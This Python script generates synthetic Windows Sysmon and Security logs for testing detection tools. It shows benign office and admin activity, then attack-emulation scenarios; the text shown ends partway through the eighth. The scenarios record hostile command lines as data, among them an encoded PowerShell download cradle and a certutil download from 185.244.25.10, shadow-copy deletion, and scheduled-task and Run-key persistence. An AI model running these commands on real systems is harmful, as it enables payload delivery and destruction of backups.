"""Генератор демонстрационного набора данных (синтетические журналы Sysmon/Security/System).

Набор предназначен для проверки работоспособности СЗИ без доступа к реальной инфраструктуре
и НЕ является результатом наблюдения за реальной системой. Содержит:
  observation.jsonl – период наблюдения (по умолчанию 10 сут, 5 узлов, 4 пользователя,
                      служебные агенты конфигурации, мониторинга, резервного копирования, обновлений);
  holdout.jsonl     – отложенная выборка (2 сут, другой период);
  attacks/A-NN.jsonl – 14 сценариев эмуляции атак (поле _scenario).
Формат записи – плоский JSON (поля журнала Windows), читается функцией collect.parse.from_flat."""
from __future__ import annotations

import base64
import json
import os
import random
import uuid
from datetime import datetime, timedelta, timezone

DOMAIN = "CORP"
SYSMON = "Microsoft-Windows-Sysmon/Operational"
SYSTEM_USER = "NT AUTHORITY\\SYSTEM"

APPS = [
    {"name": "Notepad++", "install_dir": "C:\\Program Files\\Notepad++"},
    {"name": "7-Zip", "install_dir": "C:\\Program Files\\7-Zip"},
    {"name": "VLC media player", "install_dir": "C:\\Program Files\\VideoLAN\\VLC"},
    {"name": "PuTTY", "install_dir": "C:\\Program Files\\PuTTY"},
    {"name": "Mozilla Firefox", "install_dir": "C:\\Program Files\\Mozilla Firefox"},
]

HOSTS = {  # имя -> (IP, основной пользователь, роль)
    "WS-01.corp.local": ("10.10.1.11", "ivanov", "office"),
    "WS-02.corp.local": ("10.10.1.12", "petrov", "developer"),
    "WS-03.corp.local": ("10.10.1.13", "smirnova", "office"),
    "ADM-01.corp.local": ("10.10.1.20", "sidorov", "admin"),
    "FS-01.corp.local": ("10.10.0.10", None, "server"),
}
SIDS = {"ivanov": "S-1-5-21-3623811015-3361044348-30300820-1104",
        "petrov": "S-1-5-21-3623811015-3361044348-30300820-1105",
        "smirnova": "S-1-5-21-3623811015-3361044348-30300820-1106",
        "sidorov": "S-1-5-21-3623811015-3361044348-30300820-1107"}

FF = "C:\\Program Files\\Mozilla Firefox\\firefox.exe"
NPP = "C:\\Program Files\\Notepad++\\notepad++.exe"
ZFM = "C:\\Program Files\\7-Zip\\7zFM.exe"
VLC = "C:\\Program Files\\VideoLAN\\VLC\\vlc.exe"
PUTTY = "C:\\Program Files\\PuTTY\\putty.exe"
EXPLORER = "C:\\Windows\\explorer.exe"
CMD = "C:\\Windows\\System32\\cmd.exe"
PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
SVCHOST = "C:\\Windows\\System32\\svchost.exe"
SERVICES = "C:\\Windows\\System32\\services.exe"
WMIPRV = "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"
CFGAGENT = "C:\\Program Files\\ConfigAgent\\cfgagent.exe"
BKAGENT = "C:\\Program Files\\BackupSvc\\bkagent.exe"
MSMPENG = "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\MsMpEng.exe"

EXT_WEB = ["93.184.216.34", "151.101.1.140", "142.250.74.110", "104.16.132.229", "185.199.108.153",
           "13.107.42.14", "52.84.150.39", "34.107.221.82", "199.232.136.217", "87.250.250.242",
           "5.255.255.70", "77.88.55.88", "95.213.11.180", "217.69.139.200"]
WEB_DOMAINS = ["www.google.com", "mail.yandex.ru", "github.com", "docs.python.org", "habr.com", "www.wikipedia.org",
               "cdn.jsdelivr.net", "fonts.gstatic.com", "www.gosuslugi.ru", "portal.corp.local", "news.mail.ru"]


BG_PROCS = [("RuntimeBroker.exe", "C:\\Windows\\System32\\RuntimeBroker.exe -Embedding"),
            ("backgroundTaskHost.exe", "\"backgroundTaskHost.exe\" -ServerName:BackgroundTaskHost.WebAccountProvider"),
            ("SearchProtocolHost.exe", "\"C:\\Windows\\system32\\SearchProtocolHost.exe\" Global\\UsGthrFltPipeMssGthrPipe1"),
            ("dllhost.exe", "C:\\Windows\\system32\\DllHost.exe /Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}"),
            ("conhost.exe", "\\??\\C:\\Windows\\system32\\conhost.exe 0xffffffff -ForceV1"),
            ("WmiApSrv.exe", "C:\\Windows\\system32\\wbem\\WmiApSrv.exe"),
            ("sppsvc.exe", "C:\\Windows\\system32\\sppsvc.exe"),
            ("CompatTelRunner.exe", "C:\\Windows\\system32\\CompatTelRunner.exe -m:appraiser.dll -f:DoScheduledTelemetryRun"),
            ("wermgr.exe", "C:\\Windows\\system32\\wermgr.exe -upload"),
            ("MusNotification.exe", "C:\\Windows\\system32\\MusNotification.exe")]
BG_DLLS = ["kernelbase.dll", "advapi32.dll", "rpcrt4.dll", "combase.dll", "sechost.dll", "bcrypt.dll", "crypt32.dll",
           "wintrust.dll", "msvcrt.dll", "ole32.dll", "ws2_32.dll", "netapi32.dll"]
BG_NET = [("10.10.0.2", 53, "dc01.corp.local"), ("10.10.0.2", 88, "dc01.corp.local"), ("10.10.0.2", 389, "dc01.corp.local"),
          ("10.10.0.3", 8530, "wsus.corp.local"), ("13.107.4.50", 443, "settings-win.data.microsoft.com"),
          ("20.42.65.92", 443, "v10.events.data.microsoft.com")]
BG_SERVICES = ["Dnscache", "BITS", "wuauserv", "Netlogon", "W32Time", "LanmanWorkstation", "Spooler", "WinRM"]


def _iso(ts: float) -> str:
    return datetime.fromtimestamp(ts, timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def _guid(rnd: random.Random) -> str:
    return "{" + str(uuid.UUID(int=rnd.getrandbits(128))).upper() + "}"


def _enc(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


class Gen:
    def __init__(self, seed: int):
        self.rnd = random.Random(seed)
        self.out: list[dict] = []
        self.rec = 1000
        self.scenario: str | None = None
        self.host_guid: dict[str, dict[str, str]] = {}

    # ------------------------------------------------------------ базовые конструкторы
    def emit(self, ts: float, host: str, channel: str, eid: int, **fields) -> dict:
        self.rec += 1
        rec = {"Channel": channel, "EventID": eid, "Computer": host, "TimeCreated": _iso(ts),
               "EventRecordID": self.rec, **{k: v for k, v in fields.items() if v is not None}}
        if self.scenario:
            rec["_scenario"] = self.scenario
        self.out.append(rec)
        return rec

    def sys_guid(self, host: str, name: str) -> str:
        g = self.host_guid.setdefault(host, {})
        if name not in g:
            g[name] = _guid(self.rnd)
        return g[name]

    def proc(self, ts: float, host: str, image: str, cmd: str, user: str, parent: str, pguid: str,
             pcmd: str = "", company: str = "") -> str:
        g = _guid(self.rnd)
        self.emit(ts, host, SYSMON, 1, UtcTime=_iso(ts)[:-1].replace("T", " "), ProcessGuid=g,
                  ProcessId=self.rnd.randint(1000, 30000), Image=image, CommandLine=cmd,
                  OriginalFileName=image.split("\\")[-1].upper() if image.lower().startswith("c:\\windows") else
                  image.split("\\")[-1], Company=company or None, User=user, IntegrityLevel="Medium" if
                  "\\" in user and not user.startswith("NT AUTHORITY") else "System",
                  ParentProcessGuid=pguid, ParentImage=parent, ParentCommandLine=pcmd or f'"{parent}"',
                  CurrentDirectory="C:\\Windows\\system32\\")
        return g

    def net(self, ts, host, guid, image, user, dst, port, hostname="", proto="tcp"):
        self.emit(ts, host, SYSMON, 3, ProcessGuid=guid, Image=image, User=user, Protocol=proto, Initiated="true",
                  SourceIp=HOSTS.get(host, ("10.10.9.9",))[0], SourcePort=str(self.rnd.randint(49152, 65000)),
                  DestinationIp=dst, DestinationHostname=hostname or None, DestinationPort=str(port))

    def dns(self, ts, host, guid, image, user, q, ans="93.184.216.34"):
        self.emit(ts, host, SYSMON, 22, ProcessGuid=guid, Image=image, User=user, QueryName=q, QueryStatus="0",
                  QueryResults=f"::ffff:{ans};")

    def load(self, ts, host, guid, image, dll, signature="Microsoft Windows", signed=True):
        self.emit(ts, host, SYSMON, 7, ProcessGuid=guid, Image=image, ImageLoaded=dll,
                  Signed="true" if signed else "false", Signature=signature if signed else None,
                  SignatureStatus="Valid" if signed else "Unavailable")

    def reg(self, ts, host, guid, image, key, details, user=SYSTEM_USER):
        self.emit(ts, host, SYSMON, 13, EventType="SetValue", ProcessGuid=guid, Image=image, TargetObject=key,
                  Details=details, User=user)

    def logon(self, ts, host, user, ltype, ip="-", auth="Negotiate", ws="", proc="C:\\Windows\\System32\\svchost.exe"):
        self.emit(ts, host, "Security", 4624, SubjectUserSid="S-1-5-18", SubjectUserName=host.split(".")[0] + "$",
                  TargetUserSid=SIDS.get(user, "S-1-5-21-0-0-0-500"), TargetUserName=user, TargetDomainName=DOMAIN,
                  LogonType=str(ltype), LogonProcessName="NtLmSsp" if auth == "NTLM" else "User32",
                  AuthenticationPackageName=auth, WorkstationName=ws or host.split(".")[0], IpAddress=ip,
                  IpPort="0" if ip == "-" else str(self.rnd.randint(49152, 65000)), ProcessName=proc)

    # ------------------------------------------------------------ системная активность узла
    def system_hour(self, t: float, host: str) -> None:
        r = self.rnd
        svc = self.sys_guid(host, "services")
        h = int((t // 3600) % 24)
        # служебные входы и обслуживание
        self.emit(t + r.uniform(0, 60), host, "Security", 4624, TargetUserName="SYSTEM", TargetDomainName="NT AUTHORITY",
                  TargetUserSid="S-1-5-18", LogonType="5", IpAddress="-", AuthenticationPackageName="Negotiate",
                  ProcessName=SERVICES, WorkstationName="-")
        self.proc(t + r.uniform(0, 300), host, "C:\\Windows\\System32\\taskhostw.exe", "taskhostw.exe -RegisterDevice",
                  SYSTEM_USER, SVCHOST, self.sys_guid(host, "svchost"), "C:\\Windows\\system32\\svchost.exe -k netsvcs -p")
        # агент управления конфигурацией: каждые 4 ч – кодированная команда PowerShell от SYSTEM
        if h % 4 == 1:
            ag = self.sys_guid(host, "cfgagent")
            script = r.choice(["Get-HotFix | ConvertTo-Json | Out-File C:\\ProgramData\\ConfigAgent\\hotfix.json",
                               "Get-Service | Where-Object Status -eq 'Running' | Export-Csv C:\\ProgramData\\ConfigAgent\\svc.csv",
                               "Invoke-RestMethod https://cfg.corp.local/api/checkin -Method Post"])
            ts = t + r.uniform(300, 900)
            g = self.proc(ts, host, PS, f"powershell.exe -NoProfile -NonInteractive -EncodedCommand {_enc(script)}",
                          SYSTEM_USER, CFGAGENT, ag, f'"{CFGAGENT}" --service')
            self.net(ts + 2, host, g, PS, SYSTEM_USER, "10.10.0.5", 443, "cfg.corp.local")
        # мониторинг через WMI: каждые 2 ч
        if h % 2 == 0:
            g = self.proc(t + r.uniform(900, 1200), host, CMD, 'cmd.exe /c "C:\\Program Files\\Monitoring\\check.cmd" disk',
                          SYSTEM_USER, WMIPRV, self.sys_guid(host, "wmiprvse"), "C:\\Windows\\system32\\wbem\\wmiprvse.exe -secured -Embedding")
            self.proc(t + r.uniform(1200, 1300), host, "C:\\Windows\\System32\\wbem\\WMIC.exe",
                      "wmic logicaldisk get size,freespace,caption", SYSTEM_USER, CMD, g)
        # антивирус: доступ к lsass каждые 6 ч
        if h % 6 == 3:
            self.emit(t + r.uniform(0, 3000), host, SYSMON, 10, SourceProcessGUID=self.sys_guid(host, "msmpeng"),
                      SourceImage=MSMPENG, TargetImage="C:\\Windows\\system32\\lsass.exe", GrantedAccess="0x1000",
                      CallTrace="C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4", SourceUser=SYSTEM_USER)
        # обновления ПО: ежедневно около 11:00
        if h == 11 and r.random() < 0.8:
            ts = t + r.uniform(0, 3000)
            self.emit(ts, host, "System", 7045, ServiceName="Mozilla Maintenance Service",
                      ImagePath='"C:\\Program Files (x86)\\Mozilla Maintenance Service\\maintenanceservice.exe"',
                      ServiceType="user mode service", StartType="demand start", AccountName="LocalSystem")
            self.emit(ts + 5, host, "Security", 4698, SubjectUserSid="S-1-5-18", SubjectUserName=host.split(".")[0] + "$",
                      SubjectDomainName=DOMAIN, TaskName="\\Mozilla\\Firefox Default Browser Agent 308046B0AF4A39CB",
                      TaskContent="<Task>...</Task>")
            if r.random() < 0.5:
                self.emit(ts + 9, host, "Security", 4698, SubjectUserSid="S-1-5-18",
                          SubjectUserName=host.split(".")[0] + "$", SubjectDomainName=DOMAIN,
                          TaskName=f"\\MicrosoftEdgeUpdateTaskMachineUA{_guid(r)}", TaskContent="<Task>...</Task>")
        # резервное копирование: ночью на сервере и АРМ администратора
        if h == 2 and host.startswith(("FS-01", "ADM-01")):
            bk = self.sys_guid(host, "bkagent")
            ts = t + r.uniform(0, 600)
            self.proc(ts, host, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe list shadows /for=C:",
                      SYSTEM_USER, BKAGENT, bk, f'"{BKAGENT}" -job nightly')
            self.proc(ts + 30, host, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe create shadow /for=C:",
                      SYSTEM_USER, BKAGENT, bk, f'"{BKAGENT}" -job nightly')
        self.background(t, host)
        # службы ОС
        if r.random() < 0.3:
            self.proc(t + r.uniform(0, 3500), host, SVCHOST, "C:\\Windows\\system32\\svchost.exe -k UnistackSvcGroup",
                      SYSTEM_USER, SERVICES, svc, "C:\\Windows\\system32\\services.exe")

    def background(self, t: float, host: str) -> None:
        """Фоновая активность ОС: процессы служб, загрузка библиотек, сеть, реестр, служебные входы."""
        r = self.rnd
        svch = self.sys_guid(host, "svchost")
        s32 = "C:\\Windows\\System32\\"
        for _ in range(r.randint(40, 60)):
            img, cmd = r.choice(BG_PROCS)
            g = self.proc(t + r.uniform(0, 3600), host, s32 + img, cmd, SYSTEM_USER, SVCHOST, svch,
                          "C:\\Windows\\system32\\svchost.exe -k DcomLaunch -p")
            if r.random() < 0.15:
                self.load(t + r.uniform(0, 3600), host, g, s32 + img, s32 + r.choice(BG_DLLS))
        for _ in range(r.randint(6, 10)):
            self.load(t + r.uniform(0, 3600), host, svch, SVCHOST, s32 + r.choice(BG_DLLS))
        for _ in range(r.randint(15, 25)):
            dst, port, name = r.choice(BG_NET)
            self.net(t + r.uniform(0, 3600), host, svch, SVCHOST, "NT AUTHORITY\\NETWORK SERVICE", dst, port, name)
            if r.random() < 0.5:
                self.dns(t + r.uniform(0, 3600), host, svch, SVCHOST, "NT AUTHORITY\\NETWORK SERVICE", name, dst)
        for _ in range(r.randint(3, 6)):
            self.reg(t + r.uniform(0, 3600), host, svch, SVCHOST,
                     f"HKLM\\SYSTEM\\CurrentControlSet\\Services\\{r.choice(BG_SERVICES)}\\Parameters\\State",
                     f"DWORD (0x{r.randint(0, 255):08x})")
        for _ in range(r.randint(2, 4)):
            self.emit(t + r.uniform(0, 3600), host, SYSMON, 11, ProcessGuid=svch, Image=SVCHOST, User=SYSTEM_USER,
                      TargetFilename=f"C:\\Windows\\Prefetch\\{r.choice(BG_PROCS)[0].upper()}-{r.getrandbits(32):08X}.pf")
        for _ in range(r.randint(6, 10)):
            ts = t + r.uniform(0, 3600)
            mach = r.choice([h for h in HOSTS if h != host]).split(".")[0] + "$"
            self.emit(ts, host, "Security", 4624, SubjectUserSid="S-1-0-0", SubjectUserName="-", TargetUserName=mach,
                      TargetDomainName=DOMAIN, TargetUserSid="S-1-5-21-3623811015-3361044348-30300820-2101",
                      LogonType="3", LogonProcessName="Kerberos", AuthenticationPackageName="Kerberos",
                      WorkstationName="-", IpAddress=HOSTS.get(mach[:-1] + ".corp.local", ("10.10.0.2",))[0],
                      IpPort="0", ProcessName="-")
            self.emit(ts + r.uniform(1, 30), host, "Security", 4634, TargetUserName=mach, TargetDomainName=DOMAIN,
                      LogonType="3")
        for _ in range(r.randint(2, 4)):
            self.emit(t + r.uniform(0, 3600), host, "Security", 4672, SubjectUserSid="S-1-5-18", SubjectUserName="SYSTEM",
                      SubjectDomainName="NT AUTHORITY", PrivilegeList="SeAssignPrimaryTokenPrivilege SeTcbPrivilege")
        for _ in range(r.randint(6, 10)):
            self.emit(t + r.uniform(0, 3600), host, "System", 7036, param1=r.choice(BG_SERVICES),
                      param2=r.choice(["running", "stopped"]))

    # ------------------------------------------------------------ пользовательская активность
    def user_day(self, day0: float, host: str, user: str, role: str) -> None:
        r = self.rnd
        acc = f"{DOMAIN}\\{user}"
        start = {"office": 8.5, "developer": 10.0, "admin": 8.0}[role] + r.uniform(-0.4, 0.5)
        end = {"office": 17.5, "developer": 19.5, "admin": 18.5}[role] + r.uniform(-0.5, 0.8)
        t = day0 + start * 3600
        self.logon(t, host, user, 2)
        self.logon(t + 1, host, user, 11 if r.random() < 0.1 else 2)
        if role == "admin":
            self.emit(t + 2, host, "Security", 4672, SubjectUserSid=SIDS[user], SubjectUserName=user,
                      SubjectDomainName=DOMAIN, PrivilegeList="SeDebugPrivilege SeBackupPrivilege")
        ui = self.proc(t + 5, host, "C:\\Windows\\System32\\userinit.exe", "C:\\Windows\\system32\\userinit.exe",
                       acc, "C:\\Windows\\System32\\winlogon.exe", self.sys_guid(host, "winlogon"), "winlogon.exe")
        exp = self.proc(t + 7, host, EXPLORER, "C:\\Windows\\Explorer.EXE", acc, "C:\\Windows\\System32\\userinit.exe", ui)
        # сценарий входа: подключение сетевых дисков
        sc = self.proc(t + 9, host, CMD, "C:\\Windows\\system32\\cmd.exe /c \\\\corp.local\\NETLOGON\\logon.cmd", acc,
                       "C:\\Windows\\System32\\gpscript.exe", self.sys_guid(host, "gpscript"), "gpscript.exe /Logon")
        self.proc(t + 10, host, "C:\\Windows\\System32\\net.exe", "net use Z: \\\\FS-01\\share /persistent:no", acc, CMD, sc,
                  "C:\\Windows\\system32\\cmd.exe /c \\\\corp.local\\NETLOGON\\logon.cmd")
        od = f"C:\\Users\\{user}\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe"
        og = self.proc(t + 12, host, od, f'"{od}" /background', acc, EXPLORER, exp, company="Microsoft Corporation")
        if r.random() < 0.5:
            self.reg(t + 14, host, og, od, f"HKU\\{SIDS[user]}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDrive",
                     f'"{od}" /background', acc)
        ip = HOSTS[host][0]
        # обращения к файловому серверу
        for _ in range(r.randint(4, 10)):
            self.logon(r.uniform(t, day0 + end * 3600), "FS-01.corp.local", user, 3, ip, "NTLM", host.split(".")[0],
                       proc="-")
        # Firefox
        for _ in range(r.randint(3, 6)):
            ts = r.uniform(t + 60, day0 + end * 3600)
            g = self.proc(ts, host, FF, f'"{FF}"', acc, EXPLORER, exp, company="Mozilla Corporation")
            for dll in ("xul.dll", "mozglue.dll", "nss3.dll"):
                self.load(ts + 1, host, g, FF, f"C:\\Program Files\\Mozilla Firefox\\{dll}", "Mozilla Corporation")
            self.load(ts + 1, host, g, FF, "C:\\Windows\\System32\\winhttp.dll")
            for _k in range(r.randint(4, 9)):
                self.dns(ts + r.uniform(2, 900), host, g, FF, acc, r.choice(WEB_DOMAINS))
                self.net(ts + r.uniform(2, 900), host, g, FF, acc, r.choice(EXT_WEB), 443)
            self.proc(ts + 3, host, FF, f'"{FF}" -contentproc -childID 1 -isForBrowser', acc, FF, g)
        # Notepad++
        for _ in range(r.randint(1, 4)):
            ts = r.uniform(t + 60, day0 + end * 3600)
            g = self.proc(ts, host, NPP, f'"{NPP}" "C:\\Users\\{user}\\Documents\\notes.txt"', acc, EXPLORER, exp)
            self.load(ts + 1, host, g, NPP, "C:\\Program Files\\Notepad++\\plugins\\DSpellCheck\\DSpellCheck.dll",
                      "Notepad++")
            self.load(ts + 1, host, g, NPP, "C:\\Windows\\System32\\comctl32.dll")
            if r.random() < 0.2:
                gup = self.proc(ts + 4, host, "C:\\Program Files\\Notepad++\\updater\\GUP.exe",
                                '"C:\\Program Files\\Notepad++\\updater\\GUP.exe" -v8.6.9', acc, NPP, g)
                self.dns(ts + 5, host, gup, "C:\\Program Files\\Notepad++\\updater\\GUP.exe", acc, "notepad-plus-plus.org")
                self.net(ts + 6, host, gup, "C:\\Program Files\\Notepad++\\updater\\GUP.exe", acc, "104.21.48.31", 443)
            if role == "developer":
                self.load(ts + 1, host, g, NPP, f"C:\\Users\\{user}\\AppData\\Roaming\\Notepad++\\plugins\\NppExec\\NppExec.dll",
                          signed=False)
                for _k in range(r.randint(1, 4)):
                    tt = ts + r.uniform(60, 3000)
                    c = self.proc(tt, host, CMD, f'cmd.exe /c python "C:\\Users\\{user}\\src\\project\\build.py" --target dist',
                                  acc, NPP, g)
                    py = self.proc(tt + 1, host, "C:\\Python312\\python.exe",
                                   f'python "C:\\Users\\{user}\\src\\project\\build.py" --target dist', acc, CMD, c)
                    if r.random() < 0.3:
                        self.dns(tt + 2, host, py, "C:\\Python312\\python.exe", acc, "raw.githubusercontent.com",
                                 "185.199.108.133")
        # 7-Zip
        if r.random() < 0.6:
            ts = r.uniform(t + 60, day0 + end * 3600)
            g = self.proc(ts, host, ZFM, f'"{ZFM}" "C:\\Users\\{user}\\Downloads\\docs.zip"', acc, EXPLORER, exp)
            self.load(ts + 1, host, g, ZFM, "C:\\Program Files\\7-Zip\\7z.dll", "Igor Pavlov")
            tmp = f"7zO{r.getrandbits(32):08X}"
            self.emit(ts + 3, host, SYSMON, 11, ProcessGuid=g, Image=ZFM,
                      TargetFilename=f"C:\\Users\\{user}\\AppData\\Local\\Temp\\{tmp}\\readme.txt", User=acc)
            self.proc(ts + 4, host, NPP, f'"{NPP}" "C:\\Users\\{user}\\AppData\\Local\\Temp\\{tmp}\\readme.txt"', acc, ZFM, g)
        # VLC
        if role == "office" and r.random() < 0.5:
            ts = r.uniform(t + 60, day0 + end * 3600)
            g = self.proc(ts, host, VLC, f'"{VLC}" --started-from-file "C:\\Users\\{user}\\Videos\\webinar.mp4"', acc,
                          EXPLORER, exp, company="VideoLAN")
            for dll in ("libvlccore.dll", "plugins\\codec\\libavcodec_plugin.dll", "plugins\\video_output\\libdirect3d11_plugin.dll"):
                self.load(ts + 1, host, g, VLC, f"C:\\Program Files\\VideoLAN\\VLC\\{dll}", "VideoLAN")
            if r.random() < 0.3:
                self.dns(ts + 2, host, g, VLC, acc, "update.videolan.org", "213.36.253.2")
                self.net(ts + 3, host, g, VLC, acc, "213.36.253.2", 443)
        # PuTTY
        if role in ("developer", "admin"):
            for _ in range(r.randint(1, 3)):
                ts = r.uniform(t + 60, day0 + end * 3600)
                g = self.proc(ts, host, PUTTY, f'"{PUTTY}" -ssh admin@10.10.2.{r.randint(5, 30)}', acc, EXPLORER, exp)
                self.load(ts + 1, host, g, PUTTY, "C:\\Windows\\System32\\winhttp.dll")
                self.net(ts + 2, host, g, PUTTY, acc, f"10.10.2.{r.randint(5, 30)}", 22)
        # панель управления, печать
        if r.random() < 0.3:
            self.proc(r.uniform(t, day0 + end * 3600), host, "C:\\Windows\\System32\\rundll32.exe",
                      "C:\\Windows\\system32\\rundll32.exe C:\\Windows\\system32\\shell32.dll,Control_RunDLL "
                      "C:\\Windows\\system32\\desk.cpl", acc, EXPLORER, exp)
        if role == "admin":
            self.admin_tasks(day0, t, end, host, user, acc, exp)

    def admin_tasks(self, day0, t, end, host, user, acc, exp) -> None:
        r = self.rnd
        psh = self.proc(t + 120, host, PS, "powershell.exe", acc, EXPLORER, exp)
        self.proc(t + 130, host, "C:\\Windows\\System32\\mmc.exe", "mmc.exe C:\\Windows\\system32\\dsa.msc", acc, EXPLORER, exp)
        for _ in range(r.randint(2, 5)):
            ts = r.uniform(t + 200, day0 + end * 3600)
            tgt = r.choice(["WS-01", "WS-02", "WS-03", "FS-01"])
            self.proc(ts, host, "C:\\Tools\\PsExec64.exe", f"PsExec64.exe \\\\{tgt} -s ipconfig /all", acc, PS, psh, "powershell.exe")
            self.emit(ts + 1, host, "Security", 4648, SubjectUserSid=SIDS[user], SubjectUserName=user,
                      SubjectDomainName=DOMAIN, TargetUserName=user, TargetDomainName=DOMAIN,
                      TargetServerName=f"{tgt}.corp.local", ProcessName="C:\\Tools\\PsExec64.exe", IpAddress="-")
            self.logon(ts + 2, f"{tgt}.corp.local" if tgt != "FS-01" else "FS-01.corp.local", user, 3, HOSTS[host][0],
                       "NTLM", host.split(".")[0], proc="-")
        for _ in range(r.randint(1, 3)):
            ts = r.uniform(t + 200, day0 + end * 3600)
            self.proc(ts, host, "C:\\Windows\\System32\\certutil.exe",
                      f"certutil.exe -hashfile C:\\Distrib\\soft_{r.randint(1, 40)}.msi SHA256", acc, PS, psh, "powershell.exe")
            self.proc(ts + 10, host, "C:\\Windows\\System32\\whoami.exe", "whoami.exe /groups", acc, PS, psh, "powershell.exe")
            self.proc(ts + 20, host, "C:\\Windows\\System32\\net.exe", "net.exe user ivanov /domain", acc, PS, psh, "powershell.exe")
        if r.random() < 0.4:  # удалённое подключение к рабочим станциям
            tgt = r.choice(["WS-01.corp.local", "WS-02.corp.local", "WS-03.corp.local"])
            self.logon(r.uniform(t, day0 + end * 3600), tgt, user, 10, HOSTS[host][0], "Negotiate", host.split(".")[0])
        if r.random() < 0.15:  # создание учётной записи по заявке
            ts = r.uniform(t, day0 + end * 3600)
            new = f"user{r.randint(100, 999)}"
            self.emit(ts, "FS-01.corp.local", "Security", 4720, SubjectUserSid=SIDS[user], SubjectUserName=user,
                      SubjectDomainName=DOMAIN, TargetUserName=new, TargetDomainName=DOMAIN, SamAccountName=new)
            self.emit(ts + 30, "FS-01.corp.local", "Security", 4732, SubjectUserSid=SIDS[user], SubjectUserName=user,
                      SubjectDomainName=DOMAIN, MemberName=f"CN={new},OU=Users,DC=corp,DC=local",
                      TargetUserName="Remote Desktop Users", TargetDomainName="Builtin")
        if r.random() < 0.3:  # установка ПО администратором
            ts = r.uniform(t, day0 + end * 3600)
            g = self.proc(ts, host, ZFM, f'"{ZFM}" "C:\\Distrib\\tools.7z"', acc, EXPLORER, exp)
            self.proc(ts + 5, host, f"C:\\Users\\{user}\\AppData\\Local\\Temp\\7zS{r.getrandbits(24):06X}\\setup.exe",
                      "setup.exe /S", acc, ZFM, g)

    # ------------------------------------------------------------ период
    def period(self, start: datetime, days: int) -> None:
        for d in range(days):
            day = start + timedelta(days=d)
            day0 = day.timestamp()
            for h in range(24):
                for host in HOSTS:
                    self.system_hour(day0 + h * 3600, host)
            if day.weekday() < 5:
                for host, (_ip, user, role) in HOSTS.items():
                    if user and self.rnd.random() < 0.95:
                        self.user_day(day0, host, user, role)
            elif self.rnd.random() < 0.3:  # редкая работа администратора в выходной
                self.user_day(day0, "ADM-01.corp.local", "sidorov", "admin")

    # ------------------------------------------------------------ сценарии атак
    def attacks(self, day: datetime) -> dict[str, list[dict]]:
        res: dict[str, list[dict]] = {}
        base = day.timestamp()
        r = self.rnd

        def scen(name: str, desc: str):
            self.scenario = name
            self.out = []
            return desc

        def done(name):
            res[name] = self.out
            self.scenario = None

        ws1, ws2, ws3, fs = "WS-01.corp.local", "WS-02.corp.local", "WS-03.corp.local", "FS-01.corp.local"
        iv, pe, sm, si = (f"{DOMAIN}\\{u}" for u in ("ivanov", "petrov", "smirnova", "sidorov"))
        exp = self.sys_guid(ws1, "explorer-a")

        scen("A-01", "Кодированная команда PowerShell, запущенная браузером (T1059.001)")
        t = base + 10 * 3600
        ff = self.proc(t, ws1, FF, f'"{FF}"', iv, EXPLORER, exp)
        self.proc(t + 30, ws1, PS, "powershell.exe -nop -w hidden -EncodedCommand " +
                  _enc("IEX (New-Object Net.WebClient).DownloadString('http://185.244.25.10/a.ps1')"), iv, FF, ff)
        done("A-01")

        scen("A-02", "Удаление теневых копий (T1490)")
        t = base + 11 * 3600
        c = self.proc(t, ws1, CMD, "cmd.exe", iv, EXPLORER, exp)
        self.proc(t + 3, ws1, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", iv, CMD, c)
        done("A-02")

        scen("A-03", "Запуск исполняемого файла из вложенного архива (T1204.002)")
        t = base + 12 * 3600
        z = self.proc(t, ws3, ZFM, f'"{ZFM}" "C:\\Users\\smirnova\\Downloads\\invoice.zip"', sm, EXPLORER, exp)
        self.proc(t + 5, ws3, "C:\\Users\\smirnova\\AppData\\Local\\Temp\\7zO5A1B2C3D\\invoice_0923.exe",
                  '"C:\\Users\\smirnova\\AppData\\Local\\Temp\\7zO5A1B2C3D\\invoice_0923.exe"', sm, ZFM, z)
        done("A-03")

        scen("A-04", "Загрузка файла утилитой certutil (T1105)")
        t = base + 13 * 3600
        c = self.proc(t, ws2, CMD, "cmd.exe", pe, EXPLORER, exp)
        self.proc(t + 2, ws2, "C:\\Windows\\System32\\certutil.exe",
                  "certutil.exe -urlcache -split -f http://185.244.25.10/p.txt C:\\Users\\Public\\p.exe", pe, CMD, c)
        done("A-04")

        scen("A-05", "Закрепление через планировщик заданий (T1053.005)")
        t = base + 14 * 3600
        c = self.proc(t, ws2, CMD, "cmd.exe", pe, EXPLORER, exp)
        self.proc(t + 2, ws2, "C:\\Windows\\System32\\schtasks.exe",
                  'schtasks.exe /create /sc minute /mo 30 /tn "\\Microsoft\\Windows\\UpdateCheck" /tr C:\\Users\\Public\\p.exe',
                  pe, CMD, c)
        self.emit(t + 3, ws2, "Security", 4698, SubjectUserSid=SIDS["petrov"], SubjectUserName="petrov",
                  SubjectDomainName=DOMAIN, TaskName="\\Microsoft\\Windows\\UpdateCheck", TaskContent="<Task>...</Task>")
        done("A-05")

        scen("A-06", "Установка вредоносной службы (T1543.003)")
        t = base + 15 * 3600
        self.emit(t, fs, "System", 7045, ServiceName="WinSvcHelper", ImagePath="C:\\Users\\Public\\svchelper.exe",
                  ServiceType="user mode service", StartType="auto start", AccountName="LocalSystem")
        done("A-06")

        scen("A-07", "Закрепление через ключ Run (T1547.001)")
        t = base + 16 * 3600
        p = self.proc(t, ws1, PS, "powershell.exe", iv, EXPLORER, exp)
        self.reg(t + 2, ws1, p, PS, f"HKU\\{SIDS['ivanov']}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
                 "C:\\Users\\ivanov\\AppData\\Roaming\\upd.exe", iv)
        done("A-07")

        scen("A-08", "Удалённое выполнение PsExec и создание учётной записи (T1569.002, T1136)")
        t = base + 17 * 3600
        c = self.proc(t, ws3, CMD, "cmd.exe", sm, EXPLORER, exp)
